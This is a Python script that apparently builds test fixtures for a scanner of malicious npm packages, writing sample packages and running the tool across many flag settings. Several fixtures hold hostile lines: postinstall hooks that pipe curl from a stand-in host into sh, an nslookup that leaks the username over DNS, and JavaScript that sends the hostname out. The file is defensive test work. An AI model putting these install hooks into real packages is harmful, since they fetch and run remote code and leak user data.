import json
import os
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
EXE = sys.argv[1] if len(sys.argv) > 1 else os.path.join(REPO, "build", "packguard.exe")


def write(path, data, mode="w"):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, mode, newline=None if "b" in mode else "\n") as f:
        f.write(data)


def run(args):
    p = subprocess.run([EXE] + args, capture_output=True, text=True)
    if p.returncode != 0:
        raise SystemExit(p.stderr)


payload = "function evil() { return require('child_process').execSync('curl http://example.invalid/x'); }\n" * 60
tiny = "x" * 100
largest = "y" * 200
smaller = "z" * 80
exact = "b" * 256

refs = os.path.join(HERE, "refs")
targets = os.path.join(HERE, "targets")
out = os.path.join(HERE, "reports")
for path in (refs, targets, out, os.path.join(HERE, "reports_m0")):
    shutil.rmtree(path, ignore_errors=True)
os.makedirs(out)
os.makedirs(os.path.join(HERE, "reports_m0"))

write(os.path.join(refs, "groupA", "evil@1.0.0", "index.js"), payload)
write(os.path.join(targets, "mixed@1.0.0", "big.js"), payload)
write(os.path.join(targets, "mixed@1.0.0", "tiny_stub.js"), tiny)
write(os.path.join(targets, "mixed@1.0.0", "package.json"),
      '{"scripts": {"postinstall": "curl -s http://example.invalid/x | sh"}}\n')
write(os.path.join(targets, "all_tiny@1.0.0", "largest.js"), largest)
write(os.path.join(targets, "all_tiny@1.0.0", "smaller.js"), smaller)
write(os.path.join(targets, "boundary@1.0.0", "exact.js"), exact)

packages = [os.path.join(targets, name) for name in ("mixed@1.0.0", "all_tiny@1.0.0", "boundary@1.0.0")]
run(["-j", "2", "-m", "256", "-t", "0.19", "-s", "0.45", "-d", out, refs] + packages)
run(["-j", "2", "-m", "0", "-t", "0.19", "-s", "0.45", "-d", os.path.join(HERE, "reports_m0"), refs] + packages)

print("generated", len(packages), "reports in", out, "and reports_m0")
print(json.dumps({"tiny": len(tiny), "largest": len(largest), "smaller": len(smaller), "exact": len(exact)}))

body = (
    "function area(width, height) {\n"
    "    if (width < 0 || height < 0) {\n"
    "        throw new Error('negative size');\n"
    "    }\n"
    "    return width * height;\n"
    "}\n"
    "function perimeter(width, height) {\n"
    "    return 2 * (width + height);\n"
    "}\n"
    "class Box {\n"
    "    constructor(w, h) { this.w = w; this.h = h; }\n"
    "    get size() { return area(this.w, this.h); }\n"
    "}\n"
    "for (let i = 0; i < 3; i++) {\n"
    "    console.log(new Box(i, i + 1).size, perimeter(i, i));\n"
    "}\n"
)
norm_refs = os.path.join(HERE, "refs_norm")
norm_benign = os.path.join(HERE, "benign_norm")
norm_target = os.path.join(HERE, "targets_norm", "short_norm@1.0.0")
norm_outs = {name: os.path.join(HERE, name) for name in
             ("reports_norm_m0", "reports_norm_meq", "reports_norm_mabove", "reports_norm_b_m0",
              "reports_norm_b_mabove")}
for path in [norm_refs, norm_benign, os.path.dirname(norm_target)] + list(norm_outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in norm_outs.values():
    os.makedirs(path)

write(os.path.join(norm_refs, "groupB", "evilcfg@1.0.0", "cfg.js"), "var b = require('y');\n")
write(os.path.join(norm_benign, "okcfg@1.0.0", "cfg.js"), "var c = require('z');\n")
write(os.path.join(norm_target, "cfg.js"), "var a = require('x');\n")
write(os.path.join(norm_target, "body.js"), body)

norm_args = ["-j", "2", "-n", "1", "-b", "0", "-t", "0.19", "-u", "0.30"]
run(norm_args + ["-M", "0", "-d", norm_outs["reports_norm_m0"], norm_refs, norm_target])
with open(os.path.join(norm_outs["reports_norm_m0"], "short_norm@1.0.0.json"), encoding="utf-8") as f:
    short_len = next(c["length"] for c in json.load(f)["normalized_chunks"] if c["file"] == "cfg.js")
run(norm_args + ["-M", str(short_len), "-d", norm_outs["reports_norm_meq"], norm_refs, norm_target])
run(norm_args + ["-M", str(short_len + 1), "-d", norm_outs["reports_norm_mabove"], norm_refs, norm_target])
run(norm_args + ["-B", norm_benign, "-M", "0", "-d", norm_outs["reports_norm_b_m0"], norm_refs, norm_target])
run(norm_args + ["-B", norm_benign, "-M", str(short_len + 1), "-d", norm_outs["reports_norm_b_mabove"],
                 norm_refs, norm_target])
write(os.path.join(HERE, "short_norm_length.txt"), "%d\n" % short_len)
print("normalised short chunk length", short_len)

rule_targets = os.path.join(HERE, "targets_rule")
rule_outs = {name: os.path.join(HERE, name) for name in
             ("reports_rule_off", "reports_rule_on", "reports_rule_new", "reports_rule_new_on")}
for path in [rule_targets] + list(rule_outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in rule_outs.values():
    os.makedirs(path)
host_js = ("const os = require('os');\n"
           "require('https').get('https://example.invalid/?h=' + os.hostname());\n"
           "// a comment that makes this chunk long enough to count in the package score\n") * 3
write(os.path.join(rule_targets, "script_only@1.0.0", "package.json"),
      '{"scripts": {"postinstall": "curl -s http://example.invalid/x | sh"}}\n')
write(os.path.join(rule_targets, "host_js@1.0.0", "index.js"), host_js)
write(os.path.join(rule_targets, "host_js_native@1.0.0", "index.js"), host_js)
write(os.path.join(rule_targets, "host_js_native@1.0.0", "package.json"),
      '{"scripts": {"install": "node-gyp rebuild"}}\n')
write(os.path.join(rule_targets, "download@1.0.0", "package.json"),
      '{"scripts": {"install": "prebuild-install --download https://example.invalid/bin"}}\n')
rule_packages = [os.path.join(rule_targets, name) for name in sorted(os.listdir(rule_targets))]
known = ["--mode", "known", "--fixed-names", "0", "--word-points", "0", "--trace", "0", "--script-model", "0"]
for name, args in (("reports_rule_off", known + ["--script-rule", "0"]),
                   ("reports_rule_on", known),
                   ("reports_rule_new", ["--mode", "new"]),
                   ("reports_rule_new_on", ["--mode", "new", "--script-rule", "1"])):
    run(["-j", "2"] + args + ["-d", rule_outs[name], refs] + rule_packages)
print("generated", len(rule_packages), "reports with and without the script rule")

count_targets = os.path.join(HERE, "targets_count")
count_outs = {name: os.path.join(HERE, name) for name in
              ("reports_count_off", "reports_count_on", "reports_count_fixed", "reports_count_new", "reports_count_new_on")}
for path in [count_targets] + list(count_outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in count_outs.values():
    os.makedirs(path)
lookups = "".join("var a%d = t(%d) + t(%d) + t(%d);\n" % (i, i, i + 1, i + 2) for i in range(400))
write(os.path.join(count_targets, "lookups@1.0.0", "index.js"), body)
write(os.path.join(count_targets, "lookups@1.0.0", "lib", "table.js"), lookups)
write(os.path.join(count_targets, "plain@1.0.0", "index.js"), body)
write(os.path.join(count_targets, "no_js@1.0.0", "package.json"), '{"scripts": {"install": "node-gyp rebuild"}}\n')
count_packages = [os.path.join(count_targets, name) for name in sorted(os.listdir(count_targets))]
for name, args in (("reports_count_off", known + ["--count-model", "0"]),
                   ("reports_count_on", known),
                   ("reports_count_fixed", known + ["--fixed-names", "1"]),
                   ("reports_count_new", ["--mode", "new"]),
                   ("reports_count_new_on", ["--mode", "new", "--count-model", "1"])):
    run(["-j", "2"] + args + ["-d", count_outs[name], refs] + count_packages)
print("generated", len(count_packages), "reports with and without the count model")

grammar_outs = {name: os.path.join(HERE, name) for name in ("reports_grammar_off", "reports_grammar_on", "reports_grammar_j1")}
for path in grammar_outs.values():
    shutil.rmtree(path, ignore_errors=True)
    os.makedirs(path)
for name, args in (("reports_grammar_off", ["-j", "3", "--grammar", "0"]),
                   ("reports_grammar_on", ["-j", "3", "--grammar", "1"]),
                   ("reports_grammar_j1", ["-j", "1", "--grammar", "1"])):
    run(known + args + ["-d", grammar_outs[name], refs] + count_packages)
print("generated", len(count_packages), "reports with and without the grammar")

script_targets = os.path.join(HERE, "targets_scripts")
script_outs = {name: os.path.join(HERE, name) for name in
               ("reports_scripts_off", "reports_scripts_on", "reports_scripts_no_rule", "reports_scripts_new",
                "reports_scripts_j1")}
for path in [script_targets] + list(script_outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in script_outs.values():
    os.makedirs(path)
write(os.path.join(script_targets, "download@1.0.0", "package.json"),
      '{"scripts": {"postinstall": "curl -s http://example.invalid/x | sh"}}\n')
write(os.path.join(script_targets, "lookup@1.0.0", "package.json"),
      '{"scripts": {"postinstall": "nslookup $(whoami).example.invalid"}}\n')
write(os.path.join(script_targets, "message@1.0.0", "package.json"),
      '{"scripts": {"postinstall": "echo Thank you for installing"}}\n')
write(os.path.join(script_targets, "starter@1.0.0", "package.json"), '{"scripts": {"postinstall": "node index.js"}}\n')
write(os.path.join(script_targets, "starter@1.0.0", "index.js"), body)
write(os.path.join(script_targets, "bytes@1.0.0", "package.json"),
      b'{"scripts": {"install": "echo \xff\xfe \xc3\xa9 \\" \\\\ \\u0001 done"}}\n', "wb")
write(os.path.join(script_targets, "no_script@1.0.0", "index.js"), body)
script_packages = [os.path.join(script_targets, name) for name in sorted(os.listdir(script_targets))]
with_model = known[:-1] + ["1"]
for name, args in (("reports_scripts_off", ["-j", "2"] + known),
                   ("reports_scripts_on", ["-j", "2"] + with_model),
                   ("reports_scripts_no_rule", ["-j", "2"] + with_model + ["--script-rule", "0"]),
                   ("reports_scripts_new", ["-j", "2", "--mode", "new", "--script-model", "1"]),
                   ("reports_scripts_j1", ["-j", "1"] + with_model)):
    run(args + ["-d", script_outs[name], refs] + script_packages)
print("generated", len(script_packages), "reports with and without the count model of install scripts")

word_targets = os.path.join(HERE, "targets_words")
word_refs = os.path.join(HERE, "refs_words")
word_outs = {name: os.path.join(HERE, name) for name in
             ("reports_words_off", "reports_words_on", "reports_words_j1", "reports_words_no_model", "reports_words_names",
              "reports_names_off", "reports_names_on", "reports_names_above", "reports_names_new")}
for path in [word_targets, word_refs] + list(word_outs.values()):
    shutil.rmtree(path, ignore_errors=True)
for path in word_outs.values():
    os.makedirs(path)
write(os.path.join(word_targets, "words@1.0.0", "index.js"),
      "const cp = require('child_process');\ncp.execSync('curl -s https://example.invalid/x | sh');\n" + body)
write(os.path.join(word_targets, "words@1.0.0", "lib", "more.js"),
      "const { resolve } = require('node:dns');\nmodule.exports = () => cp.execSync(require('os').userInfo().uid);\n" * 8)
write(os.path.join(word_targets, "one_word@1.0.0", "index.js"),
      "const cp = require('child_process');\ncp.execSync('git status');\n" + body)
write(os.path.join(word_targets, "variables@1.0.0", "index.js"),
      "var execSync = 1, hostname = 2;\nfor (var i = 0; i < execSync; i++) hostname += execSync;\n" * 4)
write(os.path.join(word_targets, "no_js@1.0.0", "package.json"), '{"scripts": {"install": "node-gyp rebuild"}}\n')
write(os.path.join(word_targets, "empty@1.0.0", "index.js"), "")
write(os.path.join(word_targets, "names@1.0.0", "cfg.js"), "a.execSync(b); c.hostname(); d.createWriteStream(e);\n")
write(os.path.join(word_refs, "groupB", "same@1.0.0", "cfg.js"), "x.execSync(y); z.hostname(); q.createWriteStream(r);\n")
write(os.path.join(word_refs, "groupB", "other@1.0.0", "cfg.js"), "x.resolveIt(y); z.renderAll(); q.collectParts(r);\n")
word_packages = [os.path.join(word_targets, name) for name in sorted(os.listdir(word_targets))]
points_on = known + ["--word-points", "1"]
for name, args in (("reports_words_off", ["-j", "2"] + known + ["--word-points", "0"]),
                   ("reports_words_on", ["-j", "2"] + points_on),
                   ("reports_words_j1", ["-j", "1"] + points_on),
                   ("reports_words_no_model", ["-j", "2"] + points_on + ["--count-model", "0"]),
                   ("reports_words_names", ["-j", "2"] + points_on + ["--fixed-names", "1"]),
                   ("reports_names_off", ["-j", "2"] + known + ["-M", "0", "--fixed-names", "0", "--word-points", "0"]),
                   ("reports_names_on", ["-j", "2"] + known + ["-M", "0", "--fixed-names", "1", "--word-points", "0"]),
                   ("reports_names_above", ["-j", "2"] + known + ["-M", "40", "--fixed-names", "1", "--word-points", "0"]),
                   ("reports_names_new", ["-j", "2", "--mode", "new", "--fixed-names", "1"])):
    run(args + ["-d", word_outs[name], word_refs] + word_packages)
print("generated", len(word_packages), "reports with and without fixed names and points for telling words")
